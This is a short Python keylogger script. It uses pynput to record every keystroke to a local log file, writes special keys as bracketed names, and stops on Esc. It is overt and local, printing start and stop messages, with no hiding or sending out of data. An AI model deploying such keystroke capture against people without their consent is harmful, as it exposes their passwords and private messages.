from pynput import keyboard

LOG_FILE = "log.txt"

def on_press(key):
    try:
        with open(LOG_FILE, 'a') as f:
            f.write(f"{key.char}")
    except AttributeError:
        with open(LOG_FILE, 'a') as f:
            key_str = str(key)
            if key_str == "Key.space":
                f.write(" ")
            elif "Key" in key_str:
                f.write(f"[{key_str.split(".")[1].upper()}]\n")

def on_release(key):
    if key == keyboard.Key.esc:
        return False
    
if __name__ == "__main__":
    print("Starting Keylogger... Press 'Esc' to stop.")

    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()

    print("KeyLogger stopped.")